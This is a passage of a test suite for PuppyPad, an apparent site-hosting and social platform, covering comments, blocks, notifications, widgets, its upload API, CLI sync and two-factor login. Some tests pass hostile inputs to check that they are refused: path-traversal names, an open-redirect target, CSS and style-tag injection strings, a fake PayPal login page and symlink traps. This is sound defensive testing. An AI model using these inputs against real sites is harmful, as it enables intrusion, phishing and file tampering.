  const errLines = (await req('get', '/dashboard').set('Cookie', m.cookie)).text.match(/<p class="err"[^]*?<\/p>/g) || [];
  assert.equal(errLines.filter((l) => l.includes('href="/dashboard/card"')).length, 1);
  // an empty save removes it
  await saveCard(m, '');
  assert.ok(!(await req('get', '/dashboard/card').set('Cookie', m.cookie)).text.includes('An admin removed'));
  assert.doesNotMatch((await req('get', '/dashboard').set('Cookie', m.cookie)).text, /<p class="err"[^<]*<a href="\/dashboard\/card"/);
  // the member may save again at once
  await saveCard(m, '[data-part=card] { color: blue }');
  assert.ok(await memberCss('cardnoted'));
});

test('clearing a card style: nothing to clear writes nothing, takedown leaves it alone, members are refused', async () => {
  const boss = await cardBoss();
  const m = await listedMember('cardkept');
  const logRows = () => db.prepare("SELECT COUNT(*) n FROM admin_log WHERE action = 'clear card style'").get().n;
  const before = logRows();
  assert.match((await post(boss, '/admin/card-clear', { site: 'nosuchcardsite', reason: 'x' })).text, /No site with that name\./);
  assert.match((await post(boss, '/admin/card-clear', { site: 'cardkept', reason: 'x' })).text, /No card style on that site\./);
  assert.equal(logRows(), before);
  assert.ok(!(await req('get', '/dashboard/card').set('Cookie', m.cookie)).text.includes('An admin removed'));

  await saveCard(m, '[data-part=card] { color: red }');
  // a member can't clear one
  assert.equal((await post(m, '/admin/card-clear', { site: 'cardkept', reason: 'x' })).status, 404);
  assert.ok(await memberCss('cardkept'));

  const live = db.prepare('SELECT source, css FROM card_styles WHERE user_id = ?').get(m.id);
  await post(boss, '/admin/ban', { site: 'cardkept', action: 'ban', reason: 'spam' });
  assert.deepEqual(db.prepare('SELECT source, css FROM card_styles WHERE user_id = ?').get(m.id), live);
  await post(boss, '/admin/ban', { site: 'cardkept', action: 'unban' });
  assert.deepEqual(db.prepare('SELECT source, css FROM card_styles WHERE user_id = ?').get(m.id), live);

  // a taken-down Site can still be cleared
  await post(boss, '/admin/ban', { site: 'cardkept', action: 'ban', reason: 'spam' });
  assert.match((await post(boss, '/admin/card-clear', { site: 'cardkept', reason: 'x' })).text, /Cleared the card style of cardkept\./);
  assert.equal(logRows(), before + 1);
});

test('profile comments: members comment, bots and floods are stopped, and only the owner deletes', async () => {
  const owner = await member('commented');
  const fan = await member('chatty');
  assert.match((await req('get', '/site/commented')).text, /Log in<\/a> to leave a comment/);
  await post(fan, '/comment', { site: 'commented', body: 'nice <b>pad</b>', back: '/site/commented' });
  await post(fan, '/comment', { site: 'commented', body: 'buy pills', website: 'http://spam', back: '/site/commented' }); // honeypot
  let page = (await req('get', '/site/commented')).text;
  assert.match(page, /nice &lt;b&gt;pad&lt;\/b&gt;/);
  assert.doesNotMatch(page, /buy pills/);
  const id = db.prepare("SELECT id FROM comments WHERE body LIKE 'nice%'").get().id;
  await post(fan, '/comment/delete', { id }); // not the owner: nothing happens
  assert.ok(db.prepare('SELECT 1 FROM comments WHERE id = ?').get(id));
  await post(owner, '/comment/delete', { id });
  assert.equal(db.prepare('SELECT 1 FROM comments WHERE id = ?').get(id), undefined);
  // the guestbook's limit: three in ten minutes from one connection
  const from = (body) => req('post', '/comment').set('Cookie', fan.cookie).set('X-Forwarded-For', '10.9.9.9').type('form').send({ _csrf: fan.csrf, site: 'commented', body });
  for (const n of [1, 2, 3]) assert.equal((await from(`hi ${n}`)).status, 302);
  assert.equal((await from('hi 4')).status, 429);
});

test('feed updates take likes and comments', async () => {
  const site = await member('liked');
  await upload(site, 'index.html', '<h1>new</h1>');
  const fan = await member('liker');
  await post(fan, '/follow', { site: 'liked' });
  const ev = eventOf('liked');
  await post(fan, '/like', { event: ev, back: '/feed' });
  await post(fan, '/like', { event: ev, back: '/feed' }); // twice is still one
  await post(fan, '/comment', { event: ev, body: 'love the update', back: '/feed' });
  const feed = (await req('get', '/feed').set('Cookie', fan.cookie)).text;
  assert.match(feed, /1 like <form[^]*?value="unlike"/);
  assert.match(feed, /love the update/);
  // the owner sees both under the update on their profile, and can delete the comment
  const prof = (await req('get', '/site/liked').set('Cookie', site.cookie)).text;
  assert.match(prof, /Recent activity[^]*1 like[^]*action="\/comment\/delete"[^]*love the update/);
  assert.equal((await post(fan, '/like', { event: ev, action: 'unlike', back: '/feed' })).headers.location, '/feed');
  assert.match((await req('get', '/feed').set('Cookie', fan.cookie)).text, /0 likes/);
});

test('blocking a member hides their comments and likes, ends follows, and stops new ones', async () => {
  const me = await member('blocker');
  await upload(me, 'index.html', '<h1>mine</h1>');
  const pest = await member('pest');
  await post(pest, '/follow', { site: 'blocker' });
  await post(me, '/follow', { site: 'pest' });
  await post(pest, '/comment', { site: 'blocker', body: 'old comment' });
  await post(pest, '/like', { event: eventOf('blocker') });
  await post(me, '/block', { site: 'pest' });
  assert.equal(db.prepare('SELECT COUNT(*) n FROM follows f JOIN users a ON a.id = f.follower_id JOIN users b ON b.id = f.followed_id WHERE a.username IN (\'pest\', \'blocker\') AND b.username IN (\'pest\', \'blocker\')').get().n, 0);
  // hidden on my profile for every visitor
  const page = (await req('get', '/site/blocker')).text;
  assert.doesNotMatch(page, /old comment/);
  assert.match(page, /0 likes/);
  // new comments, likes and follows go nowhere
  await post(pest, '/comment', { site: 'blocker', body: 'new comment' });
  await post(pest, '/follow', { site: 'blocker' });
  await post(pest, '/like', { event: eventOf('blocker'), action: 'like' });
  assert.equal(db.prepare("SELECT COUNT(*) n FROM comments WHERE body = 'new comment'").get().n, 0);
  assert.equal(db.prepare("SELECT COUNT(*) n FROM follows WHERE follower_id = (SELECT id FROM users WHERE username = 'pest')").get().n, 0);
  assert.match((await req('get', '/site/pest').set('Cookie', me.cookie)).text, /value="unblock">Unblock/);
  // unblocking brings the old comment back
  await post(me, '/block', { site: 'pest', action: 'unblock' });
  assert.match((await req('get', '/site/blocker')).text, /old comment/);
});

test('notifications list new followers, comments and likes, email the kinds asked for, and respect blocks', async () => {
  const me = await member('noticed');
  await upload(me, 'index.html', '<h1>hi</h1>');
  const a = await member('fan-a');
  const b = await member('fan-b');
  await post(me, '/notifications/settings', { comment: '1' });
  const mailed = mail.length;
  await post(a, '/follow', { site: 'noticed' });
  await post(a, '/like', { event: eventOf('noticed') });
  await post(b, '/comment', { site: 'noticed', body: 'hello there' });
  const sent = mail.slice(mailed).join('\n');
  assert.match(sent, /to=noticed@example.com subject="fan-b commented on your site/);
  assert.doesNotMatch(sent, /started following|liked your update/); // not asked for
  assert.match((await req('get', '/dashboard').set('Cookie', me.cookie)).text, /Notifications \(3\)/);
  const list = (await req('get', '/notifications').set('Cookie', me.cookie)).text;
  assert.match(list, /fan-b<\/a> commented on your site: "hello there"[^]*fan-a<\/a> liked your update[^]*fan-a<\/a> started following you/);
  assert.equal((list.match(/class="new"/g) || []).length, 3);
  assert.doesNotMatch((await req('get', '/dashboard').set('Cookie', me.cookie)).text, /Notifications \(/);
  // the owner can delete a comment from here, even on an update too old to show on the profile
  const cid = db.prepare("SELECT id FROM comments WHERE body = 'hello there'").get().id;
  assert.match(list, new RegExp(`name="id" value="${cid}"><input type="hidden" name="back" value="\/notifications">`));
  await post(me, '/block', { site: 'fan-b' });
  assert.doesNotMatch((await req('get', '/notifications').set('Cookie', me.cookie)).text, /fan-b/);
  assert.equal((await post(me, '/comment/delete', { id: cid, back: '/notifications' })).headers.location, '/notifications');
  assert.equal(db.prepare('SELECT 1 FROM comments WHERE id = ?').get(cid), undefined);
});

test('the weekly digest emails updates from followed sites to members who opted in, once a week', async () => {
  const reader = await member('reader');
  const writer = await member('writer');
  await post(reader, '/follow', { site: 'writer' });
  await post(reader, '/notifications/settings', { digest: '1' });
  await upload(writer, 'poem.html', '<p>roses</p>');
  const before = mail.length;
  app.housekeeping();
  assert.equal(mail.slice(before).some((m) => m.includes('to=reader@')), false); // a week hasn't passed
  db.prepare("UPDATE users SET digest_at = digest_at - ? WHERE username = 'reader'").run(8 * 86400000);
  db.prepare("UPDATE events SET created_at = created_at - ? WHERE user_id = (SELECT id FROM users WHERE username = 'writer')").run(86400000);
  app.housekeeping();
  const digest = mail.slice(before).find((m) => m.includes('to=reader@'));
  assert.match(digest, /This week on PuppyPad: 1 update from sites you follow[^]*writer updated poem\.html\nhttp:\/\/writer\.pad\.test\//);
  await new Promise((r) => setImmediate(r)); // the sent digest moves the cutoff
  const again = mail.length;
  db.prepare("UPDATE users SET digest_at = digest_at - ? WHERE username = 'reader'").run(60000);
  app.housekeeping();
  assert.equal(mail.slice(again).some((m) => m.includes('to=reader@')), false);
});

test('long lists page: notifications, profile comments, and every comment on an update', async () => {
  const me = await member('popular');
  await upload(me, 'index.html', '<h1>hi</h1>');
  const fan = await member('talker');
  const ev = eventOf('popular');
  const ids = db.prepare("SELECT id FROM users WHERE username IN ('popular', 'talker') ORDER BY username").all().map((r) => r.id); // [popular, talker]
  const add = db.prepare('INSERT INTO comments (user_id, author_id, event_id, body, created_at) VALUES (?,?,?,?,?)');
  const t = Date.now() - 60000;
  for (let i = 1; i <= 60; i++) add.run(ids[0], ids[1], null, `profile note ${i}`, t + i);
  for (let i = 1; i <= 55; i++) add.run(ids[0], ids[1], ev, `update note ${i}`, t + 100 + i);
  // profile: newest 50, then the rest on page 2
  let prof = (await req('get', '/site/popular')).text;
  assert.match(prof, /profile note 60</);
  assert.doesNotMatch(prof, /profile note 10</);
  assert.match(prof, /page 1 of 2 <a href="\/site\/popular\?cpage=2#comments">Older/);
  prof = (await req('get', '/site/popular?cpage=2')).text;
  assert.match(prof, /profile note 10</);
  assert.doesNotMatch(prof, /profile note 60</);
  // feed and profile preview the newest five under the update, with a link to the rest
  await post(fan, '/follow', { site: 'popular' });
  const feed = (await req('get', '/feed').set('Cookie', fan.cookie)).text;
  assert.match(feed, new RegExp(`<a href="/site/popular/update/${ev}">See all 55 comments</a>`));
  assert.match(feed, /update note 55</);
  assert.doesNotMatch(feed, /update note 50</);
  let page = (await req('get', `/site/popular/update/${ev}`)).text;
  assert.match(page, /update note 55</);
  assert.doesNotMatch(page, /update note 5</);
  page = (await req('get', `/site/popular/update/${ev}?page=2`)).text;
  assert.match(page, /update note 5</);
  assert.equal((await req('get', `/site/talker/update/${ev}`)).status, 404); // not talker's update
  // notifications: 50 a page, and page 2 still marks what was new on arrival
  const first = (await req('get', '/notifications').set('Cookie', me.cookie)).text;
  assert.equal((first.match(/<li class="new">/g) || []).length, 50);
  const since = first.match(/\/notifications\?page=2&amp;since=(\d+)/)[1];
  const second = (await req('get', `/notifications?page=2&since=${since}`).set('Cookie', me.cookie)).text;
  assert.match(second, /<li class="new">/);
  assert.doesNotMatch((await req('get', '/notifications').set('Cookie', me.cookie)).text, /<li class="new">/);
  // followers and following: everyone reachable, 50 a page
  const fanIns = db.prepare("INSERT INTO users (username, email, pw_hash, verified, created_at, updated_at) VALUES (?, ?, 'x', 1, ?, ?)");
  const follow = db.prepare('INSERT INTO follows (follower_id, followed_id, created_at) VALUES (?,?,?)');
  for (let i = 1; i <= 55; i++) {
    const id = fanIns.run(`fan${i}`, `fan${i}@example.com`, t, t).lastInsertRowid;
    follow.run(id, ids[0], t + i);
    follow.run(ids[0], id, t + i);
  }
  prof = (await req('get', '/site/popular')).text;
  assert.match(prof, />fan55</);
  assert.doesNotMatch(prof, />fan2</);
  assert.match(prof, /page 1 of 2 <a href="\/site\/popular\?fpage=2#followers">Older/);
  assert.match(prof, /page 1 of 2 <a href="\/site\/popular\?gpage=2#following">Older/);
  prof = (await req('get', '/site/popular?fpage=2&gpage=2')).text;
  assert.match(prof, />fan2</);
  assert.doesNotMatch(prof, />fan55</);
  // a form's way back never leads off the site
  assert.equal((await post(fan, '/comment', { site: 'popular', body: 'x', back: '//evil.example' })).headers.location, '/site/popular');
});

test('the widgets page hands out snippets, keeps a status line, and the new /_hw/ badges draw from the site', async () => {
  const m = await member('widgety');
  const page = (await req('get', '/dashboard/widgets').set('Cookie', m.cookie)).text;
  for (const s of ['/_hw/counter.svg', '/_hw/guestbook?theme=night', '/_hw/updated.svg', '/_hw/status.svg', '/webring/next?from=widgety', '/assets/buttons/made-with.svg', '/snow.js']) assert.ok(page.includes(U.esc(s)), s);
  assert.match(page, /<option value="index.html">/); // "Add to a page" suggests the member's pages

  const save = await req('post', '/dashboard/widgets/status').set('Cookie', m.cookie).type('form').send({ _csrf: m.csrf, status: ' eating <b>snacks</b>\u0007 ' + 'x'.repeat(80) });
  assert.match(decodeURIComponent(save.headers.location), /Status saved/);
  const svg = async (url) => { const r = await req('get', url, 'widgety.pad.test').buffer(true); return { type: r.headers['content-type'], text: String(r.body) }; };
  const status = await svg('/_hw/status.svg');
  assert.equal(status.type, 'image/svg+xml; charset=utf-8');
  assert.match(status.text, />eating &lt;b&gt;snacks&lt;\/b&gt; x+</); // escaped, one line, cut to 60 characters
  assert.equal(db.prepare('SELECT status FROM users WHERE username = ?').get('widgety').status.length, 60);

  db.prepare('UPDATE users SET updated_at = ? WHERE username = ?').run(Date.parse('2026-03-04T10:00:00Z'), 'widgety');
  assert.match((await svg('/_hw/updated.svg')).text, /updated 2026-03-04/);
});

test('guestbook themes come from a fixed list and stay on after signing', async () => {
  await member('gbthemes');
  const night = await req('get', '/_hw/guestbook?theme=night', 'gbthemes.pad.test');
  assert.match(night.text, /background:#14141f/);
  assert.match(night.text, /action="\/_hw\/guestbook\?theme=night"/);
  const odd = await req('get', '/_hw/guestbook?theme=%3C/style%3E', 'gbthemes.pad.test');
  assert.match(odd.text, /action="\/_hw\/guestbook"/); // unknown: the classic look
  assert.doesNotMatch(odd.text, /<\/style><\/style>/);
  const sign = await req('post', '/_hw/guestbook?theme=night', 'gbthemes.pad.test').type('form').send({ name: 'V', message: 'hi' });
  assert.equal(sign.headers.location, '/_hw/guestbook?theme=night');
});

test('"Add to a page" offers the snippet in the editor without touching the page', async () => {
  const m = await member('addwidget');
  const before = fs.readFileSync(path.join(process.env.DATA_DIR, 'sites', 'addwidget', 'index.html'), 'utf8');
  const ed = await req('get', '/dashboard/edit?path=index.html&widget=stamp-tea').set('Cookie', m.cookie);
  assert.match(ed.text, /Insert the Fuelled by tea at the cursor/);
  assert.match(ed.text, /snip="\\u003ca href=\\"http:\/\/pad.test\\">\\u003cimg src=\\"http:\/\/pad.test\/assets\/buttons\/stamp-tea.svg\\"/);
  assert.doesNotMatch((await req('get', '/dashboard/edit?path=index.html&widget=nope').set('Cookie', m.cookie)).text, /id="insert"/);
  assert.equal(fs.readFileSync(path.join(process.env.DATA_DIR, 'sites', 'addwidget', 'index.html'), 'utf8'), before);
});

test('effects are copied into the site once, through the save checks', async () => {
  const m = await member('sparkly');
  const copy = (fx) => req('post', '/dashboard/widgets/copy').set('Cookie', m.cookie).type('form').send({ _csrf: m.csrf, fx });
  assert.match(decodeURIComponent((await copy('sparkle')).headers.location), /ok=Copied sparkle.js/);
  const file = path.join(process.env.DATA_DIR, 'sites', 'sparkly', 'sparkle.js');
  assert.match(fs.readFileSync(file, 'utf8'), /prefers-reduced-motion/);
  fs.writeFileSync(file, '// mine');
  assert.match(decodeURIComponent((await copy('sparkle')).headers.location), /err=You already have sparkle.js/);
  assert.equal(fs.readFileSync(file, 'utf8'), '// mine');
  assert.match(decodeURIComponent((await copy('../x')).headers.location), /err=Pick one of the effects/);
});

test('gallery files are served with long cache headers, and nothing else under /assets', async () => {
  const bg = await req('get', '/assets/bg/stars.svg');
  assert.equal(bg.status, 200);
  assert.match(bg.headers['cache-control'], /max-age=2592000/);
  assert.equal((await req('get', '/assets/fx/snow.js')).headers['content-type'], 'text/javascript; charset=utf-8');
  for (const bad of ['/assets/bg/CREDITS.md', '/assets/bg/..%2F..%2Fserver.js', '/assets/og.png/x']) assert.equal((await req('get', bad)).status, 404, bad);
});

test('the style editor sets a gallery or own background picture', async () => {
  const m = await member('bgpicker');
  const style = require('../src/style');
  const css = path.join(process.env.DATA_DIR, 'sites', 'bgpicker', 'puppypad.css');
  const night = { ...style.PRESETS.night };
  delete night.name;
  const save = (s) => req('post', '/dashboard/style').set('Cookie', m.cookie).type('form').send({ _csrf: m.csrf, ...night, ...s });
  await upload(m, 'sky.png', 'png');
  assert.match((await req('get', '/dashboard/style').set('Cookie', m.cookie)).text, /<option value="\/sky.png">sky.png<\/option>/);

  await save({ bg: 'stars', bgmode: 'fixed' });
  assert.match(fs.readFileSync(css, 'utf8'), /body \{ background-image: url\("http:\/\/pad.test\/assets\/bg\/stars.svg"\); background-repeat: repeat; background-attachment: fixed; \}/);
  assert.deepEqual(style.parse(fs.readFileSync(css, 'utf8')), { ...night, bg: 'stars', bgmode: 'fixed' });
  assert.match((await req('get', '/dashboard/style').set('Cookie', m.cookie)).text, /value="stars" checked/);

  await save({ bg: 'own', ownbg: '/sky.png', bgmode: 'cover' });
  assert.match(fs.readFileSync(css, 'utf8'), /url\("\/sky.png"\); background-size: cover/);
  assert.match((await req('get', '/dashboard/style').set('Cookie', m.cookie)).text, /value="own" checked/);

  await save({ bg: '' });
  assert.doesNotMatch(fs.readFileSync(css, 'utf8'), /background-image/);
  for (const bad of [{ bg: 'own', ownbg: '/x.html' }, { bg: 'own', ownbg: '/a"); } body { x: url("b.png' }, { bg: 'nope' }, { bg: 'stars', bgmode: 'wobble' }]) {
    assert.match(decodeURIComponent((await save(bad)).headers.location), /err=Pick each setting/);
  }
});

test('the HTTP API: a per-member key uploads, lists, deletes and reads site info through the dashboard checks', async () => {
  const m = await member('apidog');
  const call = (method, url, key) => req(method, url).set('Authorization', `Bearer ${key}`);
  assert.equal((await req('get', '/api/site')).status, 401);
  assert.equal((await req('get', '/api/site').set('Cookie', m.cookie)).status, 401); // the login cookie is not a key

  const make = (password) => req('post', '/dashboard/api').set('Cookie', m.cookie).type('form').send({ _csrf: m.csrf, action: 'new', password });
  assert.match((await make('wrongpassword')).text, /Wrong password/);
  const page = (await make('longpassword1')).text;
  const key = page.match(/<pre>(pp_[\w-]+)<\/pre>/)[1];
  assert.match(page, /npx @puppypad\/cli login --url http:\/\/pad\.test/);
  assert.match(page, /api_key: \$\{\{ secrets\.PUPPYPAD_API_KEY \}\}/); // GitHub's syntax, not a template slot
  assert.equal(db.prepare('SELECT api_key FROM users WHERE username = ?').get('apidog').api_key, U.sha(key)); // only its hash is kept

  const site = await call('get', '/api/site', key);
  assert.equal(site.body.name, 'apidog');
  assert.equal(site.body.url, 'http://apidog.pad.test/');
  assert.equal(site.body.quota_bytes, 1048576);

  const up = await call('post', '/api/upload', key).field('dir', 'pics')
    .attach('files', Buffer.from('<p>hi</p>'), 'about.html').attach('files', Buffer.from('gif'), { filepath: 'old/cat.gif' })
    .attach('files', Buffer.from('x'), 'evil.php').attach('files', Buffer.from('x'), { filepath: '../../escape.html' });
  assert.equal(up.status, 200);
  assert.deepEqual(up.body.saved, ['pics/about.html', 'pics/old/cat.gif']);
  assert.equal(up.body.skipped.length, 2);
  assert.ok(!fs.existsSync(path.join(process.env.DATA_DIR, 'sites', 'escape.html')));

  const phish = await call('post', '/api/upload', key).attach('files', Buffer.from('<title>PayPal login</title>'), 'login.html');
  assert.deepEqual(phish.body.saved, ['login.html']);
  assert.ok(db.prepare("SELECT 1 FROM reports WHERE site = 'apidog' AND reason = 'Auto-flag'").get()); // the same phishing check

  const big = await call('post', '/api/upload', key).attach('files', Buffer.alloc(1048576 + 1), 'big.png');
  assert.equal(big.status, 400);

  const listing = (await call('get', '/api/files', key)).body.files;
  assert.deepEqual(listing.map((f) => f.path), ['index.html', 'login.html', 'pics/about.html', 'pics/old/cat.gif']);
  assert.equal(listing[2].sha256, U.sha('<p>hi</p>')); // the CLI skips files whose hash matches

  // a file's bytes come back as a download, never as a page on this origin
  const got = await call('get', '/api/file?path=pics/about.html', key).buffer(true);
  assert.equal(got.body.toString(), '<p>hi</p>');
  assert.equal(got.headers['content-type'], 'application/octet-stream');
  assert.equal(got.headers['content-disposition'], 'attachment');
  for (const bad of ['nope.html', '../apidog/index.html', '']) assert.equal((await call('get', `/api/file?path=${bad}`, key)).status, 404, bad);

  // many paths at once, as JSON or as a repeated form field
  await call('post', '/api/upload', key).attach('files', Buffer.from('a'), 'a.txt').attach('files', Buffer.from('b'), 'b.txt');
  assert.deepEqual((await call('post', '/api/delete', key).send({ paths: ['a.txt', 'gone.txt'] })).body, { deleted: ['a.txt'], missing: ['gone.txt'] });
  assert.deepEqual((await call('post', '/api/delete', key).type('form').send('paths=b.txt')).body, { deleted: ['b.txt'], missing: [] });
  assert.equal((await call('post', '/api/delete', key).send({ paths: ['../x.html'] })).status, 400);
  assert.equal((await call('post', '/api/delete', key).send({ paths: Array(101).fill('x.txt') })).status, 400);

  assert.deepEqual((await call('post', '/api/delete', key).send({ path: 'pics/old/cat.gif' })).body, { deleted: 'pics/old/cat.gif' });
  assert.ok(!fs.existsSync(path.join(process.env.DATA_DIR, 'sites', 'apidog', 'pics', 'old'))); // the empty folder goes too
  assert.equal((await call('post', '/api/delete', key).type('form').send({ path: 'nope.html' })).status, 404);
  assert.equal((await call('get', '/api/nothing', key)).status, 404);
  const junk = await call('post', '/api/delete', key).set('Content-Type', 'application/json').send('{oops');
  assert.equal(junk.status, 400);
  assert.match(junk.body.error, /could not be read/);

  // a moderator take-down stops it; a restore brings it back
  db.prepare('UPDATE users SET banned = 1 WHERE username = ?').run('apidog');
  assert.equal((await call('get', '/api/site', key)).status, 403);
  db.prepare('UPDATE users SET banned = 0 WHERE username = ?').run('apidog');

  // switching it off, or changing the password, ends the key
  await req('post', '/dashboard/api').set('Cookie', m.cookie).type('form').send({ _csrf: m.csrf, action: 'revoke' });
  assert.equal((await call('get', '/api/site', key)).status, 401);
  const key2 = (await make('longpassword1')).text.match(/<pre>(pp_[\w-]+)<\/pre>/)[1];
  assert.equal((await call('get', '/api/site', key2)).status, 200);
  await req('post', '/account/password').set('Cookie', m.cookie).type('form').send({ _csrf: m.csrf, password: 'longpassword1', new_password: 'longpassword2', confirm_password: 'longpassword2' });
  assert.equal((await call('get', '/api/site', key2)).status, 401);
});

test('the CLI pushes only changed files, deletes only with --delete, and pulls the site back', async () => {
  const m = await member('clidog');
  const key = (await req('post', '/dashboard/api').set('Cookie', m.cookie).type('form').send({ _csrf: m.csrf, action: 'new', password: 'longpassword1' }))
    .text.match(/<pre>(pp_[\w-]+)<\/pre>/)[1];
  // the app picks the site by Host, and fetch can't set that header, so a tiny front door sets it
  const server = require('http').createServer((rq, rs) => { rq.headers.host = 'pad.test'; app(rq, rs); });
  await new Promise((r) => server.listen(0, '127.0.0.1', r));
  const tmp = fs.mkdtempSync(path.join(os.tmpdir(), 'puppypad-cli-'));
  Object.assign(process.env, { PUPPYPAD_API_KEY: key, PUPPYPAD_URL: `http://127.0.0.1:${server.address().port}`, XDG_CONFIG_HOME: tmp });
  const out = [];
  const write = process.stdout.write;
  const cli = async (...args) => {
    out.length = 0;
    process.stdout.write = (s) => out.push(s);
    try { await require('../cli/puppypad').main(args); } finally { process.stdout.write = write; }
    return out.join('');
  };
  const live = path.join(process.env.DATA_DIR, 'sites', 'clidog');
  const src = path.join(tmp, 'site');
  try {
    fs.mkdirSync(path.join(src, 'pics'), { recursive: true });
    fs.mkdirSync(path.join(src, '.git'));
    fs.writeFileSync(path.join(src, 'index.html'), '<h1>mine</h1>');
    fs.writeFileSync(path.join(src, 'pics', 'cat.gif'), 'gif');
    fs.writeFileSync(path.join(src, '.git', 'HEAD'), 'ref');
    fs.writeFileSync(path.join(src, 'run.php'), 'x');

    assert.match(await cli('push', src, '--dry-run'), /would upload {2}index\.html/);
    assert.equal(fs.readFileSync(path.join(live, 'index.html'), 'utf8') === '<h1>mine</h1>', false);
    const first = await cli('push', src);
    assert.match(first, /Not uploading 1 file .*run\.php/);
    assert.match(first, /Uploaded 2\./);
    assert.equal(fs.readFileSync(path.join(live, 'pics', 'cat.gif'), 'utf8'), 'gif');
    assert.ok(!fs.existsSync(path.join(live, '.git')));
    assert.match(await cli('push', src), /is up to date/);

    fs.writeFileSync(path.join(live, 'extra.html'), 'made on the dashboard');
    fs.writeFileSync(path.join(src, 'index.html'), '<h1>changed</h1>');
    assert.match(await cli('push', src), /^upload {2}index\.html\nUploaded 1\./m); // extra.html stays without --delete
    assert.ok(fs.existsSync(path.join(live, 'extra.html')));
    // a failed upload stops --delete, since what it would remove may be what the failed file replaces
    fs.writeFileSync(path.join(src, 'huge.png'), Buffer.alloc(1048576 + 1));
    await assert.rejects(cli('push', src, '--delete'), /huge\.png \(too big\).*Nothing was deleted/);
    assert.ok(fs.existsSync(path.join(live, 'extra.html')));
    fs.rmSync(path.join(src, 'huge.png'));
    assert.match(await cli('push', src, '--delete'), /delete {2}extra\.html/);
    assert.ok(!fs.existsSync(path.join(live, 'extra.html')));

    // the server turns spaces into underscores; the CLI compares by that name so nothing is re-sent or deleted
    fs.writeFileSync(path.join(src, 'my page.html'), 'spaced');
    assert.match(await cli('push', src, '--delete'), /upload {2}my_page\.html\nUploaded 1, deleted 0\./);
    assert.match(await cli('push', src, '--delete'), /is up to date/);
    fs.writeFileSync(path.join(src, 'my  page.html'), 'clash');
    await assert.rejects(cli('push', src), /would both be stored as my_page\.html/);
    fs.rmSync(path.join(src, 'my  page.html'));
    await cli('delete', 'my_page.html');
    fs.rmSync(path.join(src, 'my page.html'));

    const back = path.join(tmp, 'back');
    assert.match(await cli('pull', back), /Downloaded 2 of 2/);
    assert.equal(fs.readFileSync(path.join(back, 'index.html'), 'utf8'), '<h1>changed</h1>');
    assert.match(await cli('pull', back), /already here/);
    const trap = path.join(tmp, 'trap');
    fs.mkdirSync(path.join(tmp, 'elsewhere'));
    fs.mkdirSync(trap);
    fs.symlinkSync(path.join(tmp, 'elsewhere'), path.join(trap, 'pics'), 'junction'); // junction: Windows makes it without admin, elsewhere it's a plain symlink
    await assert.rejects(cli('pull', trap), /symlink/);
    assert.ok(!fs.existsSync(path.join(tmp, 'elsewhere', 'cat.gif')));
    // nested below the symlink: refused before any folder is made outside
    const nest = path.join(tmp, 'nest');
    fs.mkdirSync(path.join(nest, 'pics', 'sub', 'deep'), { recursive: true });
    fs.writeFileSync(path.join(nest, 'pics', 'sub', 'deep', 'dog.gif'), 'dog');
    await cli('push', nest);
    const trap2 = path.join(tmp, 'trap2');
    fs.mkdirSync(path.join(tmp, 'elsewhere2'));
    fs.mkdirSync(path.join(trap2, 'pics'), { recursive: true });
    fs.symlinkSync(path.join(tmp, 'elsewhere2'), path.join(trap2, 'pics', 'sub'), 'junction');
    await assert.rejects(cli('pull', trap2), /Not writing pics\/sub\/deep\/dog\.gif: it leads outside .* through a symlink/);
    assert.deepEqual(fs.readdirSync(path.join(tmp, 'elsewhere2')), []);
    fs.mkdirSync(path.join(tmp, 'elsewhere2', 'deep'));
    fs.writeFileSync(path.join(tmp, 'elsewhere2', 'deep', 'dog.gif'), 'mine');
    await assert.rejects(cli('pull', trap2), /symlink/);
    assert.equal(fs.readFileSync(path.join(tmp, 'elsewhere2', 'deep', 'dog.gif'), 'utf8'), 'mine');
    await cli('delete', 'pics/sub/deep/dog.gif');
    assert.match(await cli('delete', 'pics/cat.gif', 'nope.gif'), /deleted {2}pics\/cat\.gif\nnot found {2}nope\.gif/);
    assert.match(await cli('info'), /clidog {2}http:\/\/clidog\.pad\.test\//);
    assert.match(await cli('list'), /index\.html/);

    await cli('login'); // takes the key from PUPPYPAD_API_KEY and saves it privately
    const saved = path.join(tmp, 'puppypad', 'config.json');
    assert.equal(JSON.parse(fs.readFileSync(saved, 'utf8')).key, key);
    if (process.platform !== 'win32') assert.equal(fs.statSync(saved).mode & 0o777, 0o600);
    await cli('logout');
    assert.ok(!fs.existsSync(saved));

    process.env.PUPPYPAD_API_KEY = 'pp_wrong';
    await assert.rejects(cli('info'), /unknown API key/);
  } finally {
    for (const k of ['PUPPYPAD_API_KEY', 'PUPPYPAD_URL', 'XDG_CONFIG_HOME']) delete process.env[k];
    server.close();
    fs.rmSync(tmp, { recursive: true, force: true });
  }
});

test('TOTP codes match RFC 6238', () => {
  const s = 'GEZDGNBVGY3TQOJQGEZDGNBVGY3TQOJQ'; // "12345678901234567890"
  assert.equal(U.totp(s, 1), '287082');
  assert.equal(U.totp(s, Math.floor(1111111109 / 30)), '081804');
  assert.equal(U.totpStep(s, '287082', 59000), 1);
  assert.equal(U.totpStep(s, '287082', 200000), 0);
  assert.match(U.newTotpSecret(), /^[A-Z2-7]{32}$/);
});

test('two-factor login: turning it on, logging in with a code or a recovery code, resets, turning it off, and logging out everywhere', async () => {
  const m = await member('twofa');
  const step = () => Math.floor(Date.now() / 30000);
  const setup = await req('get', '/account/2fa').set('Cookie', m.cookie);
  assert.equal(setup.headers['cache-control'], 'no-store');
  assert.match(setup.text, /aria-label="QR code for your two-factor key"[^>]*><svg [^]*<\/svg>/);
  const secret = setup.text.match(/name="secret" value="([A-Z2-7]{32})"/)[1];
  const on = (code, password = 'longpassword1') => post(m, '/account/2fa/on', { secret, code, password });
  assert.equal((await on(U.totp(secret, step() + 5))).status, 400);
  assert.equal((await on(U.totp(secret, step()), 'wrongpassword')).status, 400);
  const onStep = step();
  const shown = await on(U.totp(secret, onStep));
  const codes = shown.text.match(/<pre>([^<]+)<\/pre>/)[1].split('\n');
  assert.equal(codes.length, 10);
  assert.match((await req('get', '/site/twofa').set('Cookie', m.cookie)).text, /Recovery codes left: 10\./);

  const login = async () => (await req('post', '/login').type('form').send({ username: 'twofa', password: 'longpassword1' })).text.match(/name="token" value="([^"]+)"/)[1];
  const second = (token, code) => req('post', '/login/2fa').type('form').send({ token, code });
  let token = await login();
  assert.equal((await second(token, U.totp(secret, onStep))).status, 401); // the code that turned it on works once
  assert.equal((await second('nope', U.totp(secret, onStep + 1))).status, 400);
  const ok = await second(token, U.totp(secret, onStep + 1));
  assert.equal(ok.headers.location, '/dashboard');
